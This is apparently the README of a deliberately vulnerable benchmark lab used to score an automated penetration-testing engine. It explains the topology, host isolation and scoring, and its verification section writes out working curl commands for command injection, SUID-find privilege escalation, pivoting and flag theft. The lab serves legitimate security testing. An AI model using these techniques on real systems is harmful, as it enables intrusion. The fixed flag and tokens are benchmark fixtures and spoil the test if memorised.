# Deep-dive benchmark lab

**LAB ONLY — deliberately vulnerable and disposable.** This directory builds a
two-network range for the `medjed deepdive` benchmark. The foothold has an
unauthenticated command endpoint and a local privilege-escalation fixture; the
victim has a fixed token and a root-only flag. Run it on an isolated host, never
on a network you do not own. The lab is a fixture: the vulnerabilities, tokens
and flag are fixed strings. The engine, the kernel gate, the ledger and the seal
are the real components under test.

The harness requires a Linux host: it drives rootful Podman, nftables and
systemd. `benchmark/run.py` refuses to start without them, with an explicit
error rather than failing later.

## Topology

```
attacker host
   |  edge 172.31.0.0/24 (bridge, not internal)
   |
   +-- foothold 172.31.0.10
   |      app.py       :8080   /exec?cmd=...  drops to nobody
   |      shellsrv.py  :4444   token foothold-token
   |      /tmp/token-victim    0600 root (read after the vector)
   |      vector: suid-find | suid-bash | sudo-find
   |
   |  inner 172.31.1.0/24 (bridge, internal: true)
   |
   +-- victim 172.31.1.20
          shellsrv.py  :4444   token victim-token
          /root/flag.txt 0600  MEDJED{deep-dive-lateral}
          vector: same as the case
```

- No published ports. The host uses the bridge IPs.
- No `restart` policy. `down -v` removes containers and networks.
- The foothold is dual-homed; the victim is on `inner` only. The host reaches
  `172.31.0.10` directly and must not reach `172.31.1.20`. That asymmetry is the
  pivot the benchmark measures.

### Host isolation (measured, not assumed)

Rootful Podman with netavark still installs a host route to the `internal`
network (`172.31.1.0/24 dev podman2`), so `internal: true` alone does **not**
keep the host off the victim. `benchmark/run.py up` therefore installs a scoped
nftables guard:

```
table inet medjed_lab
  chain output { type filter hook output priority -10; policy accept; }
    ip daddr 172.31.1.0/24 drop
```

Host-originated traffic to the inner subnet is dropped; container-to-container
traffic is forwarded through the bridge and is unaffected, so the foothold can
still pivot. `down` deletes the table. `up` verifies both directions and fails
closed if the host can reach the victim.

### Backend: rootful Podman via passwordless sudo

If the plain `docker` command is a rootless Podman wrapper, it has no host
route to its bridge IPs: `curl 172.31.0.10` fails and the benchmark cannot run.
In that case the runner uses rootful Podman:

```
sudo -n PODMAN_COMPOSE_PROVIDER=<docker-compose> podman compose -f <case> ...
```

`run.py` discovers the Compose provider (`~/.docker/cli-plugins/docker-compose`
or a system path), starts `podman.socket` if needed, and imports the local base
image into the rootful store once if it is only in the rootless store. The
import is a local `podman save`/`podman load`; nothing is pulled from a
registry. The literal `docker ps` check is rootless, so use
`sudo docker ps` / `sudo docker network ls` to inspect the lab's rootful
containers and networks.

## Files

```
benchmark/lab/                  the fixture image
  app.py                        /exec?cmd=... as nobody; X-Lab: cmdi on /
  shellsrv.py                   POST /exec {"token","cmd"} as nobody
  labexec.py                    fork + setgroups/setgid/setuid 65534 + exec
  entrypoint.sh                 ROLE/VECTOR setup, flag/token, service start
  Dockerfile                    FROM localhost/kali-recon:latest, no installs
  victim.flag                   /root/flag.txt content
benchmark/cases/compose.template.yaml
benchmark/generate.py           renders cases/<id>/compose.yaml + cases.json
benchmark/vectors.json          vector -> expected nodes
benchmark/cases.json            id, compose, target, vector, expect
benchmark/cases/<id>/compose.yaml
benchmark/roe.lab.json          the lab RoE (schema 1)
benchmark/run.py                list | up | down | run
benchmark/coverage.py           declared vs validated templates
benchmark/results/              generated: episodes + coverage.json (not committed)
benchmark/run/<case>/           generated: engine state, report, seal
```

## Quick start

```bash
cd /path/to/medjed

python3 benchmark/generate.py          # render the three case files
python3 benchmark/run.py list
python3 benchmark/run.py up --case full-chain
python3 benchmark/run.py run --case full-chain --json
python3 benchmark/run.py down --case full-chain
```

`run --case` leaves the lab up for inspection. `run --all` runs the matrix in
order, tears down each case before the next (the subnets are fixed), and tears
down the last one at the end. `up --case` automatically stops a different case
that is still running.

`run.py` exits 0 on success, 1 on a failed assertion (node, ledger, seal), and 2
when the engine is not ready. If `bin/medjed deepdive` is missing, `run --case`
still brings the lab up, prints `ENGINE NOT READY`, and names the steps it could
not run. `run --all` checks the engine before starting anything.

## Manual verification (full chain)

Start the case (the runner also performs these checks itself):

```bash
python3 benchmark/run.py up --case full-chain
```

From the host:

```bash
curl -sS http://172.31.0.10:8080/health
# ok

curl -sS --get --data-urlencode 'cmd=id' http://172.31.0.10:8080/exec
# uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)

curl -sS -o /dev/null -D - http://172.31.0.10:8080/ | grep -i '^x-lab:'
# X-Lab: cmdi

curl --max-time 3 -sS http://172.31.1.20:4444/health
# must fail: the host has no route through the nft guard; curl exits 28
```

Through the foothold:

```bash
curl -sS --get --data-urlencode 'cmd=curl -sS --max-time 3 http://172.31.1.20:4444/health' \
  http://172.31.0.10:8080/exec
# ok

curl -sS --get --data-urlencode 'cmd=find /tmp -maxdepth 0 -exec id \;' \
  http://172.31.0.10:8080/exec
# uid=65534(nobody) gid=65534(nogroup) euid=0(root) groups=65534(nogroup)
# SUID find gives euid 0. The oracle parses the id record and accepts a real
# uid of 0 or an effective uid of 0; a bare "euid=0(root)" substring is not
# accepted as proof of a real uid of 0.

curl -sS --get --data-urlencode 'cmd=cat /tmp/token-victim' \
  http://172.31.0.10:8080/exec
# permission denied: the token is 0600 root

curl -sS --get --data-urlencode 'cmd=find /tmp/token-victim -maxdepth 0 -exec cat {} \;' \
  http://172.31.0.10:8080/exec
# victim-token (the SUID find read it with euid 0)
```

Pivot and flag (the outer `cmd` is double-quoted so the inner JSON survives; the
JSON needs `\\;` because `\;` is not a valid JSON escape):

```bash
curl -sS --get --data-urlencode \
  "cmd=curl -sS -X POST --data-binary '{\"token\":\"victim-token\",\"cmd\":\"id\"}' http://172.31.1.20:4444/exec" \
  http://172.31.0.10:8080/exec
# uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)

curl -sS --get --data-urlencode \
  "cmd=curl -sS -X POST --data-binary '{\"token\":\"victim-token\",\"cmd\":\"find /root/flag.txt -exec cat {} \\\\;\"}' http://172.31.1.20:4444/exec" \
  http://172.31.0.10:8080/exec
# MEDJED{deep-dive-lateral}
```

Tear down and check for leftovers:

```bash
python3 benchmark/run.py down --case full-chain
docker ps -a                 # rootless; empty
sudo docker ps -a            # rootful; empty
sudo docker network ls       # no <case>_edge / <case>_inner
sudo nft list table inet medjed_lab   # no such table
ip -4 route | grep 172.31    # no lab routes
```

## Results

`run` writes `benchmark/results/<case>.json`:

```json
{
  "schema": 1,
  "case": "full-chain",
  "vector": "suid-find",
  "nodes": {"map": true, "foothold": true, "privesc": true, "pivot": true,
            "lateral": true, "report": true},
  "node_evidence": {"map": ["<sha256>", "<sha256>"], "foothold": ["<sha256>"],
                    "privesc": ["<sha256>"], "pivot": ["<sha256>"],
                    "lateral": ["<sha256>"], "report": ["<sha256>"]},
  "reward": 1.0,
  "actions": 12,
  "ledger": "benchmark/run/full-chain/ledger/deepdive-lab.jsonl",
  "seal": "benchmark/run/full-chain/seal.json",
  "duration_seconds": 42.1,
  "stop_reason": "no_template",
  "ledger_verified": true,
  "seal_verified": true,
  "observed": {"identity": "uid=65534(nobody) ...", "token": "victim-token",
               "privesc": "uid=65534(nobody) ... euid=0(root) ...",
               "pivot_identity": "uid=65534(nobody) ...",
               "flag": "MEDJED{deep-dive-lateral}",
               "host_blocked": "..."},
  "flag_evidence": "<sha256>"
}
```

Reward is the fraction of `expect` nodes reached; there is no bonus for the
report node. `benchmark/cases.json` lists `report` in the full-chain `expect`
list, so the six-node chain is 1.0 and a missing report is 5/6. `nodes` always
contains the six node names, but the runner does not score the engine's stdout
claim: a node is true only when the engine report has an `oracle_ok` step for
it, the ledger has an executed result for that action id, and the record's
`stdout_digest` resolves to a content-addressed file under the case evidence
directory whose bytes hash back to the digest. A names-only or `"false"`
stdout payload scores zero.

Each run starts from a clean per-case `--state`, `--ledger` and `--evidence`
directory. The ledger named by the engine is accepted only when it resolves
inside that state directory, every record belongs to the run's engagement, and
the file was written after the run started. The old `<home>/var/ledger`
fallback is gone, so a recycled or externally planted ledger cannot be sealed
as new evidence. The runner asserts every `expect` node, runs `medjed ledger
verify`, runs `medjed seal` (it tries `--ledger <dir> --out <file>` first and
falls back to the kernel's `--ledger <file> --roe <file>` shape), then `seal
verify`. A failed assertion is still written as an episode so the failure is
inspectable.

If a node is missing, the runner prints the engine's own failed-oracle steps
from `benchmark/run/<case>/report.json` (template, instrument, target). A common
transport mistake is an instrument that sends `--data-urlencode "<payload>"`
instead of `--data-urlencode "cmd=<payload>"`: the lab's `/exec` then answers
HTTP 400 `missing cmd parameter`. The lab's self-check uses the correct query.

## Coverage

```bash
python3 benchmark/coverage.py
python3 benchmark/coverage.py --check   # fail if the artifact is stale
```

This joins `benchmark/results/*.json` with `rules/deepdive/*.json` and writes
`benchmark/results/coverage.json`. It reports **declared** (in the corpus) vs
**validated** (confirmed by a lab episode) counts per phase and tag. The
`generated_at` field must not predate any result or report file it reads:
`--check` fails with exit 1 and names the newer inputs, and a normal write
refuses to produce an artifact whose timestamp predates them. Validation
is exact when the engine's run report is available: coverage reads
`benchmark/run/<case>/report.json` and counts only steps whose `oracle_ok` is
true. If the result carries an explicit validated-template list and no report
exists, that list is used. Otherwise it falls back to a conservative inference:
map/access/pivot/lateral by node, escalate only when the result's vector flavor
(`suid`+`find`, `suid`+`bash`, `sudo`+`find`) appears in the template's
id/name/tags. An unmatched escalate template stays declared-only on purpose; a
SUID-find success must not validate a SUID-bash procedure. The `method` field in
`coverage.json` records which sources were used (`report oracles`, `explicit
template list`, `node+vector inference`, or a combination).

## Adding a vector

1. Add the vector to `benchmark/vectors.json` with `description`, `path`,
   `privesc`, and `expect`.
2. Teach `benchmark/lab/entrypoint.sh` the new `VECTOR` case: apply the
   fixture, and fail loudly if a required binary is missing (see `sudo-find`).
3. Add the case to `MATRIX` in `benchmark/generate.py`, then run it.
4. Add the matching reviewed template under `rules/deepdive/` (the engine's
   corpus, not this directory) and a self-check entry in
   `benchmark/run.py:VECTOR_CHECKS`.
5. Run `python3 benchmark/run.py run --case <id>` and then `coverage.py`.

Keep the vector a local fixture. Do not add a network service or a new
credential to the victim without updating the topology, the RoE, and the
coverage expectations.

## Verification status

Measured on 2026-12-08 against the local `localhost/kali-recon:latest` image:

- `up` passed its self-check for `full-chain` (SUID find), `suid-bash` and
  `sudo-find`: `/exec` runs as nobody, the vector yields root, the token is
  readable, and the victim answers through the foothold. (The token was
  world-readable at that time; the 2026-12-09 note below makes it root-only.)
- The host cannot reach `172.31.1.20` (curl exit 28, timeout) while the foothold
  can. The nft guard is present while a case is up and absent after `down`.
- A real kernel ledger (1,051 records) passes `medjed ledger verify`; the
  `seal --ledger <dir>` form fails on this kernel and the `--ledger <file>
  --roe <roe> ` fallback produces a seal that `seal verify` accepts.
- The success path was exercised with a stub engine: reward 1.0, all six nodes,
  ledger and seal verified. A missing engine exits 2 with `ENGINE NOT READY`
  after bringing the lab up, without writing a result.
- `coverage.py` validated a SUID-find episode against the SUID-find template
  only; the SUID-bash template stayed declared-only. Explicit template IDs take
  precedence over node inference.

The first real engine build reached `map`, `foothold` and `report` but not
`privesc`: its `dd-http-privesc` instrument sent the payload as
`--data-urlencode "<payload>"`, while the lab expects `cmd=<payload>`, so
`/exec` answered HTTP 400. The runner prints the failed engine steps and writes
the episode with exit 1. That transport is corpus code under `instruments/` and
`rules/deepdive/`, not part of this directory. All 14 `dd-http-privesc`
templates now supply the full `cmd=<shell>` value (matching `dd-http-flag`), and
`deepdive/tests/test_templates.py` enforces the convention; the three cases have
not been re-run against the lab since that fix.

The 2026-12-09 hardening pass changed the node/ledger/evidence cross-check, the
reward formula, the oracle templates, and the root-only token. It is covered by
`deepdive/tests` and `benchmark/tests` (no containers); the three cases were
not re-run against the lab in that pass.

## Limits

- **Payload authority.** The kernel gates the network target; the remote
  command is a template literal, not a CLI flag. Treat `rules/deepdive/` as
  code.
- **Pivot scope.** The kernel judges the entry action (the foothold). The inner
  subnet is authorized in the RoE, but each inner command is not a separate
  kernel decision. The lab makes this visible.
- **Credentials in the ledger.** A pivot command carries the victim token in its
  params, so the ledger records it. The lab tokens are fixtures; in a real
  engagement this is a known kernel limit.
- **Token is root-only.** `/tmp/token-victim` is 0600 root. The lab self-check
  runs the case's privesc vector before reading it, and the engine's token
  template requires a root session and tries the same three vector commands.
  A case that only measures the pivot must provide its own prerequisite instead
  of assuming the token is world-readable.
- **Fixed lab flag.** `/root/flag.txt` is the committed
  `MEDJED{deep-dive-lateral}` fixture. The runner requires the flag-pivot step,
  a ledger record on the foothold host, and an evidence blob containing the
  observed flag, but it cannot distinguish a fabricated blob from a real one
  when the engine runs on the same host. A per-run nonce would need the lab to
  inject a fresh flag at container start; this offline fixture does not do that.
- **CIDR expansion.** A /24 is 254 host actions; the map phase can be slow. The
  engine's `--max-hosts` bounds it. `run.py` uses the contract command without
  extra flags.
- **Fixed subnets.** Only one case runs at a time. `up` stops a different
  running case; `run --all` is sequential. `up`, `down` and `run` also take an
  exclusive lock at `benchmark/run/lab.lock`: a second invocation fails with
  `another benchmark run is active` instead of sharing the fixed subnets, state
  and ledger. Two concurrent runs would delete/recreate each other's state and
  append to the same ledger, so the earlier seal could never verify.
- **Host isolation is enforced by the runner, not by Compose.** If you start a
  case with `docker compose` directly and skip `run.py`, the host may reach the
  victim. Always use `run.py up` (or install the nft guard yourself) before
  trusting the pivot measurement.
- **Rootful requirement.** Rootless Podman cannot reach the bridge IPs from the
  host. The runner refuses to proceed without passwordless sudo rather than
  produce a misleading benchmark.
- **Instrument subset.** The runner uses the repo's `instruments/` by default.
  If an unrelated manifest is temporarily invalid, set
  `MEDJED_BENCH_INSTRUMENTS=<dir>` to narrow the engine to the deep-dive
  instruments. The episode then uses that subset; do not use it to skip a
  broken deep-dive instrument.
- **Declared vs validated.** A template is validated only when a lab episode
  confirms its oracle. The coverage report keeps the two counts separate.
- **No AD chain yet.** Kerberoast/AS-REP/ADCS/lateral-exec templates are the
  next corpus; the schema and instruments are the extension point.
